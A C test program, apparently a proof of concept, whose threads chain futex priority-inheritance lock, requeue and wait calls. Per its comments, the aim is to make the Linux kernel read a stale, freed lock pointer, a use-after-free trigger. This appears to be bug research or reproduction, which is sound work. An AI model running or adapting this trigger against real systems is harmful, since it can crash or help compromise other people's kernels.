/* uaf6_test.c — EDEADLK 后 waiter 线程持有 f_hold，另一线程争用
   → 链 walk 以 waiter task 为 owner，读取其残留 pi_blocked_on->lock (W->lock) */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain,*f_hold;
static volatile int waiter_ready, owner_started, waiter_waiting, do_contend;

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}

static void *waiter_thread(void *x){
  (void)x;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=1;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("waiter wait ret=%ld errno=%d\n",w,errno);
  /* 成为 f_hold 的 owner */
  long lh=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("waiter acquired f_hold ret=%ld errno=%d tid=%d\n",lh,errno,gettid());
  while(!do_contend) usleep(1000);
  sleep(3);
  printf("waiter done\n");
  return NULL;
}

static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("owner lock chain ret=%ld\n",lch);
  return NULL;
}

static void *contender(void *x){
  (void)x;
  printf("contender locking f_hold...\n");
  long l=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("contender lock f_hold ret=%ld errno=%d\n",l,errno);
  return NULL;
}

int main(void){
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_hold  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;*f_hold=0;
  pthread_t tw,to,tc;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno);
  sleep(2);                 /* 等 waiter 超时并取得 f_hold */
  printf("hold val=%u\n",*f_hold);
  do_contend=1;
  pthread_create(&tc,NULL,contender,NULL);
  sleep(3);
  printf("done\n");
  return 0;
}
